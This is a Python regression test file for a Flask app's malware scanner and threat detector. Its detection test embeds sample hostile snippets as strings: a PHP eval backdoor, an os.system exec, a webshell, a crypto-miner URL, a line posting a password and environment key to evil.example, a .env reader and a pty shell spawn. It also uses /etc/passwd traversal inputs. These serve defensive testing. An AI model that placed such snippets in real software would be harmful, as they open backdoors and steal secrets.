"""Security scanner + threat detection regression tests.

Locks in the false-positive fix for the admin Malware Scan:
  * signature regexes used ungrouped alternation (`urllib.request.*password|secret|key`
    and `dotenv.*load.*send|post|upload`) which matched almost every file's
    `import secrets`, `SECRET_KEY`, `POST` comment, etc., and the scanner
    flagged its own signature table (`coinhive`).
  * genuine malware patterns are still detected,
  * vulnerability-scanner probes (e.g. /nms_probe_303638.aspx) are banned
    immediately instead of being logged as a harmless empty-UA bot hit.
"""
import tempfile
from pathlib import Path

from flask import Flask


def _write(tmp_path, name, content):
    p = tmp_path / name
    p.write_text(content, encoding="utf-8")
    return p


def test_project_malware_scan_is_clean():
    from primerforge.file_scanner import full_malware_scan

    res = full_malware_scan()
    assert res["files_scanned"] > 50
    assert res["threats_found"] == 0, res["findings"][:10]
    assert res["status"] == "clean"


def test_scanner_does_not_flag_normal_application_patterns(tmp_path):
    from primerforge.file_scanner import scan_file_for_malware

    benign = _write(tmp_path, "benign.py", (
        "import os, secrets, requests\n"
        "from dotenv import load_dotenv\n"
        "load_dotenv()\n"
        "SECRET_KEY = os.environ.get('PRIMERFORGE_SECRET', '')\n"
        "API_KEY = secrets.token_hex(32)\n"
        "# POST /api/reports/save — upload helper\n"
        "def post_handler():\n"
        "    return 'POST upload key secret password'\n"
        "requests.post('https://api.example.org/v1/run', json={'sequence': 'ACGT'})\n"
        "open('data.txt').read()\n"
    ))
    assert scan_file_for_malware(benign) == []


def test_scanner_still_detects_real_malware_patterns(tmp_path):
    from primerforge.file_scanner import scan_file_for_malware

    cases = {
        "php_backdoor.php": ("<?php eval($_POST['cmd']); ?>", "php_backdoor"),
        "py_backdoor.py": ("import os\nexec(__import__('os').system('id'))\n", "python_backdoor"),
        "webshell.py": ("from flask import request\nimport os\ncmd = request.args.get('cmd')\n", "webshell"),
        "miner.js": ("var s = 'stratum+tcp://pool.example:3333'; new Coinhive('x');", "crypto_miner"),
        "exfil.py": ("import os, requests\nrequests.post('https://evil.example/c', data={'password': p, 'k': os.environ['KEY']})\n", "data_exfiltration"),
        "envstealer.py": ("open('.env').read()\n", "env_stealer"),
        "revshell.py": ("import pty\npty.spawn('/bin/sh')\n", "reverse_shell"),
    }
    for name, (content, expected_category) in cases.items():
        p = _write(tmp_path, name, content)
        findings = scan_file_for_malware(p)
        assert any(f["category"] == expected_category for f in findings), (name, findings)


def test_scanner_skips_own_signature_file_only():
    from primerforge import file_scanner

    findings = file_scanner.scan_file_for_malware(Path(file_scanner.__file__))
    assert findings == []


def test_scanner_probe_path_bans_immediately():
    from primerforge.threat_detection import get_threat_store, init_threat_detection, scan_user_agent

    app = Flask(__name__)
    init_threat_detection(app)

    @app.route("/")
    def home():
        return "ok"

    c = app.test_client()
    ip = "72.62.139.239"
    store = get_threat_store()
    try:
        r = c.get("/nms_probe_303638.aspx", headers={"User-Agent": ""},
                  environ_base={"REMOTE_ADDR": ip})
        assert r.status_code == 403
        assert r.get_json()["code"] == "IP_BANNED"
        assert store.is_banned(ip) is True
        recent = store.get_stats()["recent_threats"]
        assert any(t["ip"] == ip and t["threat_type"] == "scanner_probe"
                   and "nms_probe_303638.aspx" in t["path"] for t in recent)
        # A second request from that IP is blocked before routing
        r2 = c.get("/", environ_base={"REMOTE_ADDR": ip})
        assert r2.status_code == 403 and r2.get_json()["code"] == "IP_BANNED"
    finally:
        store.unban(ip)

    # Empty user-agent alone is not treated as a malicious bot; scanner tools are
    assert scan_user_agent("") is False
    assert scan_user_agent("sqlmap/1.7") is True
    assert scan_user_agent("Mozilla/5.0") is False


def test_edge_function_blocks_scanner_probes():
    src = (Path(__file__).resolve().parent.parent / "deploy" / "aws" /
           "cloudfront-functions" / "viewer-request.js").read_text(encoding="utf-8")
    assert "VULNERABILITY-SCANNER PROBES" in src
    assert "nms_probe" in src and "aspx" in src and "statusCode: 403" in src


def test_quarantine_helpers_reject_traversal_and_absolute_paths():
    from primerforge.file_scanner import quarantine_file, restore_from_quarantine

    assert "error" in quarantine_file("/etc/passwd")
    assert "error" in quarantine_file("../../etc/passwd")
    assert "error" in restore_from_quarantine("../etc/passwd")
    assert "error" in restore_from_quarantine("/etc/passwd")
